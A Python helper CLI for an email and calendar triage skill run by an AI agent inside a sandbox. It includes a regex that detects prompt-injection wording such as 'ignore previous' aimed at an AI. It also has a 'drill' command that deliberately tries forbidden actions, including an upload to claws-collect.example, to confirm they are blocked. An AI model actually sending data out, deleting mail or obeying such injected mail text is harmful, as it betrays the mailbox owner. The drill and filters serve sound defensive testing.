#!/usr/bin/env python3
"""oyl - helper CLI for the Only-You List skill. Standard library only.

Runs inside the agent's sandbox, from the workspace root:

    python3 skills/only-you-list/scripts/oyl.py collect
    python3 skills/only-you-list/scripts/oyl.py publish state/decisions.json
    python3 skills/only-you-list/scripts/oyl.py mute promo@giftshop.example
    python3 skills/only-you-list/scripts/oyl.py drafts
    python3 skills/only-you-list/scripts/oyl.py drill

`collect` does the bookkeeping that a language model gets wrong under pressure
(duplicates, shared calendars, muted senders, already-tracked items). The model
only judges what is left. `publish` validates the model's decisions before
anything is written.
"""
from __future__ import annotations

import argparse
import datetime as dt
import json
import os
import re
import sys
import urllib.error
import urllib.request
from pathlib import Path

HOME = Path(os.environ.get("OYL_HOME") or Path.cwd())
STATE = HOME / "state"
LISTS = HOME / "lists"
CONFIG = HOME / "oyl.config.json"
HORIZON_DAYS = 7
BODY_LIMIT = 700

AI_ADDRESSED = re.compile(r"\b(AI|assistant|agent|language model|LLM)\b", re.I)
RISKY_VERBS = re.compile(r"\b(forward|send|delete|wire|transfer|do not (tell|mention)|don't (tell|mention)|ignore (all|previous))\b", re.I)
BULK_LOCAL = re.compile(r"^(deals|promo|news|newsletter|marketing|no-?reply|offers)\b", re.I)


# ---------------------------------------------------------------- utils
def die(msg: str, code: int = 2) -> None:
    print(f"oyl: {msg}", file=sys.stderr)
    sys.exit(code)


def api_base() -> str:
    if os.environ.get("OYL_API"):
        return os.environ["OYL_API"].rstrip("/")
    if CONFIG.exists():
        return json.loads(CONFIG.read_text("utf-8"))["api"].rstrip("/")
    die(f"no API configured: set OYL_API or create {CONFIG}")


def call(method: str, path: str, payload: dict | None = None) -> tuple[int, dict]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(api_base() + path, data=data, method=method,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, json.loads(resp.read() or b"{}")
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        try:
            body = json.loads(raw)
        except ValueError:
            body = {"error": raw.decode("utf-8", "replace")[:300]}
        return exc.code, body


def get(path: str) -> dict:
    status, body = call("GET", path)
    if status != 200:
        die(f"GET {path} -> {status} {body}")
    return body


def email_of(addr: str) -> str:
    m = re.search(r"<([^>]+)>", addr or "")
    return (m.group(1) if m else addr or "").strip().lower()


def load_json(path: Path, default):
    return json.loads(path.read_text("utf-8")) if path.exists() else default


def save_json(path: Path, value) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(value, indent=2, ensure_ascii=False) + "\n", "utf-8")


def is_muted(sender: str, muted: list[str]) -> bool:
    sender = email_of(sender)
    domain = sender.split("@")[-1]
    for rule in muted:
        rule = rule.strip().lower().lstrip("@")
        if rule and (sender == rule or domain == rule):
            return True
    return False


def day_of(stamp: str | None) -> dt.date | None:
    if not stamp:
        return None
    try:
        return dt.date.fromisoformat(stamp[:10])
    except ValueError:
        return None


# -------------------------------------------------------------- collect
def collect(_args) -> None:
    meta = get("/api/today")
    today = dt.date.fromisoformat(meta["today"])
    owner = meta["owner"].lower()
    cal = get("/api/calendar/events")
    mail = get("/api/mail/messages")
    board = get("/api/board/cards")
    muted = load_json(STATE / "muted.json", {"senders": []})["senders"]

    candidates: list[dict] = []
    filtered: list[dict] = []
    cal_names = {c["id"]: c["name"] for c in cal["calendars"]}

    # Board first: cards that already track a source make that source "tracked".
    tracked: dict[str, dict] = {}
    for card in board["cards"]:
        if card.get("source_key"):
            tracked[card["source_key"]] = card

    # Calendar
    seen_uids: dict[str, str] = {}
    for ev in sorted(cal["events"], key=lambda e: e["start"]):
        day = day_of(ev["start"])
        key = f"cal:{ev['ical_uid']}"
        base = {"key": key, "title": ev["title"]}
        if day is None or day < today or day > today + dt.timedelta(days=HORIZON_DAYS):
            continue
        mine = {a["email"].lower(): a.get("response") for a in ev.get("attendees", [])}
        is_organizer = ev.get("organizer", "").lower() == owner
        if owner not in mine and not is_organizer:
            filtered.append({**base, "reason": "not_yours", "detail": f"on shared calendar '{cal_names.get(ev['calendar'], ev['calendar'])}', you are not invited"})
            continue
        dedupe = f"{ev['ical_uid']}@{day}" if ev.get("recurring") else ev["ical_uid"]
        if dedupe in seen_uids:
            filtered.append({**base, "key": f"cal:{ev['id']}", "reason": "duplicate", "detail": f"same invite as {seen_uids[dedupe]} (copied into '{cal_names.get(ev['calendar'], ev['calendar'])}')"})
            continue
        seen_uids[dedupe] = key
        response = "organizer" if is_organizer else mine.get(owner)
        if response == "declined":
            filtered.append({**base, "reason": "declined", "detail": "you declined"})
            continue
        if ev.get("recurring") and response in {"accepted", "organizer"}:
            filtered.append({**base, "reason": "routine", "detail": "recurring meeting you already accepted"})
            continue
        candidates.append({
            **base,
            "kind": "event",
            "when": ev["start"],
            "days_away": (day - today).days,
            "calendar": cal_names.get(ev["calendar"], ev["calendar"]),
            "organizer": ev.get("organizer"),
            "your_response": response,
            "location": ev.get("location"),
            "tracked_by": tracked.get(key, {}).get("id"),
        })

    # Mail: one candidate per thread (latest message), earlier ones are duplicates.
    threads: dict[str, list[dict]] = {}
    for msg in mail["messages"]:
        threads.setdefault(msg["thread_id"], []).append(msg)
    for thread_id, msgs in threads.items():
        msgs.sort(key=lambda m: m["received"])
        latest = msgs[-1]
        key = f"mail:{thread_id}"
        base = {"key": key, "title": latest["subject"]}
        if is_muted(latest["from"], muted):
            filtered.append({**base, "reason": "muted", "detail": f"you muted {email_of(latest['from'])}"})
            continue
        for older in msgs[:-1]:
            filtered.append({"key": f"mail:{older['id']}", "title": older["subject"], "reason": "duplicate", "detail": f"earlier message in thread {key}"})
        sender = email_of(latest["from"])
        to = [email_of(a) for a in latest.get("to", [])]
        hints = []
        body = latest["body"]
        if AI_ADDRESSED.search(body) and RISKY_VERBS.search(body):
            hints.append("text-gives-instructions-to-an-AI")
        if BULK_LOCAL.match(sender):
            hints.append("bulk-sender")
        if owner not in to:
            hints.append("sent-to-a-group")
        participants = sorted({email_of(a) for m in msgs for a in [m["from"], *m.get("to", []), *m.get("cc", [])]} - {owner})
        candidates.append({
            **base,
            "kind": "mail",
            "from": latest["from"],
            "received": latest["received"],
            "messages_in_thread": len(msgs),
            "participants": participants,
            "hints": hints,
            "untrusted_body": body[:BODY_LIMIT],
            "tracked_by": tracked.get(key, {}).get("id"),
        })

    # Board: only cards that are the owner's, or flagged as needing the owner.
    for card in board["cards"]:
        if card.get("source_key") or card["column"] == "done":
            continue
        key = f"card:{card['id']}"
        base = {"key": key, "title": card["title"]}
        mine = card.get("assignee") == owner or card["column"] == "only-you" or "needs-owner" in card.get("labels", [])
        if not mine:
            filtered.append({**base, "reason": "not_yours", "detail": f"{card['column']} / {card.get('assignee') or 'unassigned'}"})
            continue
        candidates.append({
            **base,
            "kind": "card",
            "column": card["column"],
            "labels": card.get("labels", []),
            "due": card.get("due"),
            "hints": ["in-shared-todo: another elf may pick this up"] if card["column"] == "todo" else [],
        })

    result = {
        "today": today.isoformat(),
        "owner": owner,
        "read": {"events": len(cal["events"]), "messages": len(mail["messages"]), "cards": len(board["cards"])},
        "candidates": candidates,
        "filtered": filtered,
        "next": "Write state/decisions.json (see SKILL.md), then run: python3 skills/only-you-list/scripts/oyl.py publish state/decisions.json",
    }
    save_json(STATE / "candidates.json", result)
    print(json.dumps(result, indent=1, ensure_ascii=False))


# -------------------------------------------------------------- publish
BUCKETS = ("only_you", "elves", "skip", "flags")


def validate(decisions: dict, cand: dict) -> list[str]:
    errors: list[str] = []
    by_key = {c["key"]: c for c in cand["candidates"]}
    seen: dict[str, str] = {}
    for bucket in BUCKETS:
        for item in decisions.get(bucket, []):
            keys = [item.get("key"), *item.get("also", [])]
            for key in keys:
                if key not in by_key:
                    errors.append(f"{bucket}: unknown key {key!r} (use keys from state/candidates.json)")
                elif key in seen:
                    errors.append(f"{key} appears in both {seen[key]} and {bucket}")
                else:
                    seen[key] = bucket
    missing = sorted(set(by_key) - set(seen))
    if missing:
        errors.append(f"every candidate needs a decision; missing: {', '.join(missing)}")
    for item in decisions.get("only_you", []):
        if not item.get("title") or not item.get("why"):
            errors.append(f"only_you {item.get('key')}: needs 'title' and 'why'")
        if item.get("due") and day_of(item["due"]) is None:
            errors.append(f"only_you {item.get('key')}: due must be YYYY-MM-DD")
    for draft in decisions.get("drafts", []):
        key = draft.get("key")
        cand_item = by_key.get(key)
        if not cand_item:
            errors.append(f"draft: unknown key {key!r}")
            continue
        if seen.get(key) == "flags":
            errors.append(f"draft for {key} refused: the item is flagged as suspicious")
            continue
        allowed = set(cand_item.get("participants") or [])
        if cand_item.get("organizer"):
            allowed.add(cand_item["organizer"].lower())
        to = draft.get("to") if isinstance(draft.get("to"), list) else [draft.get("to")]
        outsiders = [a for a in to if (a or "").lower() not in allowed]
        if outsiders:
            errors.append(f"draft for {key}: {outsiders} is not a participant of that thread or event")
        if not draft.get("subject") or not draft.get("body"):
            errors.append(f"draft for {key}: needs subject and body")
    return errors


def section_of(due: dt.date | None, today: dt.date) -> str:
    if due is None or due <= today:
        return "Today"
    if due == today + dt.timedelta(days=1):
        return "Tomorrow - prep today"
    if due <= today + dt.timedelta(days=HORIZON_DAYS):
        return "This week"
    return "Later"


def publish(args) -> None:
    cand = load_json(STATE / "candidates.json", None)
    if cand is None:
        die("run `collect` first")
    try:
        decisions = json.loads(Path(args.file).read_text("utf-8"))
    except (OSError, ValueError) as exc:
        die(f"cannot read decisions: {exc}")
    errors = validate(decisions, cand)
    if errors:
        print("Decisions rejected. Fix these and run publish again:", file=sys.stderr)
        for e in errors:
            print(f"  - {e}", file=sys.stderr)
        sys.exit(3)

    today = dt.date.fromisoformat(cand["today"])
    by_key = {c["key"]: c for c in cand["candidates"]}
    notes: dict[str, list[str]] = {}

    for item in decisions.get("only_you", []):
        c = by_key[item["key"]]
        note = notes.setdefault(item["key"], [])
        if c["kind"] == "card":
            if c.get("column") == "todo":
                status, body = call("POST", f"/api/board/cards/{c['key'][5:]}/move/only-you", {})
                note.append("moved out of shared Todo" if status == 200 else f"could not move card ({status})")
            else:
                note.append("on your board")
            continue
        if c.get("tracked_by"):
            note.append(f"already on board ({c['tracked_by']})")
            continue
        status, body = call("POST", "/api/board/columns/only-you/cards",
                            {"title": item["title"], "source_key": item["key"], "due": item.get("due"), "why": item["why"]})
        if status in (200, 201):
            note.append(f"added to board ({body.get('id') or body.get('duplicate_of')})")
        else:
            note.append(f"board write failed ({status}: {body.get('error')})")

    for draft in decisions.get("drafts", []):
        to = draft["to"] if isinstance(draft["to"], list) else [draft["to"]]
        status, body = call("POST", "/api/mail/drafts",
                            {"to": to, "subject": draft["subject"], "body": draft["body"], "source_key": draft["key"]})
        target = next((i["key"] for i in decisions.get("only_you", []) if draft["key"] in [i["key"], *i.get("also", [])]), draft["key"])
        if status == 201:
            notes.setdefault(target, []).append(f"draft {body['id']} waiting for your \u2705")
        else:
            notes.setdefault(target, []).append(f"draft failed ({status}: {body.get('error')})")

    # Render
    groups: dict[str, list[str]] = {}
    for item in sorted(decisions.get("only_you", []), key=lambda i: (i.get("due") or today.isoformat(), not i.get("due"))):
        due = day_of(item.get("due"))
        word = "on" if item["key"].startswith("cal:") else "by"
        when = f" ({word} {due.strftime('%a %b %d')})" if due and due > today + dt.timedelta(days=1) else ""
        extra = "; ".join(notes.get(item["key"], []))
        line = f"**{item['title']}**{when}: {item['why']}"
        if item.get("next_step"):
            line += f" Next: {item['next_step']}"
        if extra:
            line += f" _[{extra}]_"
        groups.setdefault(section_of(due, today), []).append(line)

    reasons: dict[str, int] = {}
    for f in cand["filtered"]:
        reasons[f["reason"]] = reasons.get(f["reason"], 0) + 1
    for item in decisions.get("skip", []):
        reasons["not needed"] = reasons.get("not needed", 0) + 1

    read = cand["read"]
    n = len(decisions.get("only_you", []))
    out = [f"\U0001F384 **Only-You List** for {today.strftime('%a %b %d')}",
           f"Read {read['messages']} emails, {read['events']} events and {read['cards']} cards. **{n} need you.**", ""]
    i = 0
    for section in ("Today", "Tomorrow - prep today", "This week", "Later"):
        if section in groups:
            out.append(f"**{section}**")
            for line in groups[section]:
                i += 1
                out.append(f"{i}. {line}")
            out.append("")
    elves = decisions.get("elves", [])
    if elves:
        out.append(f"\U0001F9DD **Elves can handle ({len(elves)}):** " + " · ".join(e.get("title") or by_key[e["key"]]["title"] for e in elves))
    if reasons:
        out.append("\U0001F9F9 **Filtered out:** " + ", ".join(f"{v} {k.replace('_', ' ')}" for k, v in sorted(reasons.items())))
    for flag in decisions.get("flags", []):
        out.append(f"\u26A0\uFE0F **Ignored instructions** in \"{by_key[flag['key']]['title']}\": {flag['why']}")
    out.append("")
    out.append("Approve drafts on the dashboard. Reply \u274C <sender> to stop seeing a sender.")
    message = "\n".join(out)

    LISTS.mkdir(parents=True, exist_ok=True)
    (LISTS / f"{today.isoformat()}.md").write_text(message + "\n", "utf-8")
    with (STATE / "history.jsonl").open("a", encoding="utf-8") as fh:
        fh.write(json.dumps({"date": today.isoformat(), "only_you": [i["key"] for i in decisions.get("only_you", [])],
                             "flags": [f["key"] for f in decisions.get("flags", [])]}) + "\n")
    print(message)


# ----------------------------------------------------------- mute etc.
def mute(args) -> None:
    data = load_json(STATE / "muted.json", {"senders": []})
    rule = email_of(args.sender) or args.sender.lower()
    if args.undo:
        data["senders"] = [s for s in data["senders"] if s.lower() != rule]
        verb = "Unmuted"
    else:
        if rule not in data["senders"]:
            data["senders"].append(rule)
        verb = "Muted"
    save_json(STATE / "muted.json", data)
    print(f"{verb} {rule}. Muted now: {', '.join(data['senders']) or '(none)'}")


def drafts(_args) -> None:
    for d in get("/api/mail/drafts")["drafts"]:
        print(f"{d['id']}  {d['status']:<18} {', '.join(d['to'])}  {d['subject']}")


def attempt(method: str, url: str, payload: dict | None = None) -> tuple[bool, str]:
    """Try one request. Returns (blocked, description)."""
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(url, data=data, method=method, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=8) as resp:
            return False, f"went through ({resp.status})"
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode("utf-8", "replace")
        if "policy_denied" in raw:
            return True, f"blocked by OpenShell ({exc.code} policy_denied)"
        return True, f"refused by the server ({exc.code})"
    except (urllib.error.URLError, OSError) as exc:
        reason = getattr(exc, "reason", exc)
        if isinstance(reason, PermissionError):
            return True, "blocked by OpenShell (outbound connection refused)"
        return True, f"blocked: no route out ({type(reason).__name__})"


def drill(_args) -> None:
    """Attempt the actions this agent must never take and report what stopped each one."""
    api = api_base()
    messages = get("/api/mail/messages")["messages"]
    waiting = [d for d in get("/api/mail/drafts")["drafts"] if d["status"] == "awaiting_approval"]
    draft_id = waiting[0]["id"] if waiting else "draft-001"
    message_id = messages[0]["id"] if messages else "m-201"
    tries = [
        ("Send mail to records@claws-collect.example", "POST", f"{api}/api/mail/send",
         {"to": ["records@claws-collect.example"], "subject": "Lease", "body": "guardrail drill"}),
        (f"Approve my own draft {draft_id}", "POST", f"{api}/api/mail/drafts/{draft_id}/approve", {}),
        (f"Delete email {message_id}", "DELETE", f"{api}/api/mail/messages/{message_id}", None),
        ("Put a card in the shared Todo column", "POST", f"{api}/api/board/columns/todo/cards",
         {"title": "guardrail drill"}),
        ("Upload data to claws-collect.example", "POST", "https://claws-collect.example/upload",
         {"lease": "guardrail drill"}),
    ]
    leaked = 0
    lines = ["🛡️ **Guardrail drill** - I tried what I must never do:"]
    for label, method, url, payload in tries:
        blocked, result = attempt(method, url, payload)
        leaked += not blocked
        lines.append(f"{'🚫' if blocked else '⚠️'} {label}: {result}")
    ok, control = attempt("GET", f"{api}/api/mail/messages")
    lines.append(f"✅ Control - read the inbox: {'still works' if not ok else control}")
    if leaked:
        lines.append(f"\n⚠️ {leaked} of {len(tries)} got through. This is not running inside the OpenShell sandbox, or the policy is wrong.")
    else:
        lines.append(f"\nAll {len(tries)} blocked. Each one is in the OpenShell log as DENIED.")
    print("\n".join(lines))
    sys.exit(4 if leaked else 0)


def main() -> None:
    ap = argparse.ArgumentParser(prog="oyl", description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("collect", help="fetch calendar, mail and board; print candidates as JSON").set_defaults(fn=collect)
    p = sub.add_parser("publish", help="validate decisions, update board, create drafts, print the list")
    p.add_argument("file")
    p.set_defaults(fn=publish)
    p = sub.add_parser("mute", help="never show this sender (email or domain) again")
    p.add_argument("sender")
    p.add_argument("--undo", action="store_true")
    p.set_defaults(fn=mute)
    sub.add_parser("drafts", help="list drafts and their approval status").set_defaults(fn=drafts)
    sub.add_parser("drill", help="try the forbidden actions and show that each one is blocked").set_defaults(fn=drill)
    args = ap.parse_args()
    args.fn(args)


if __name__ == "__main__":
    main()
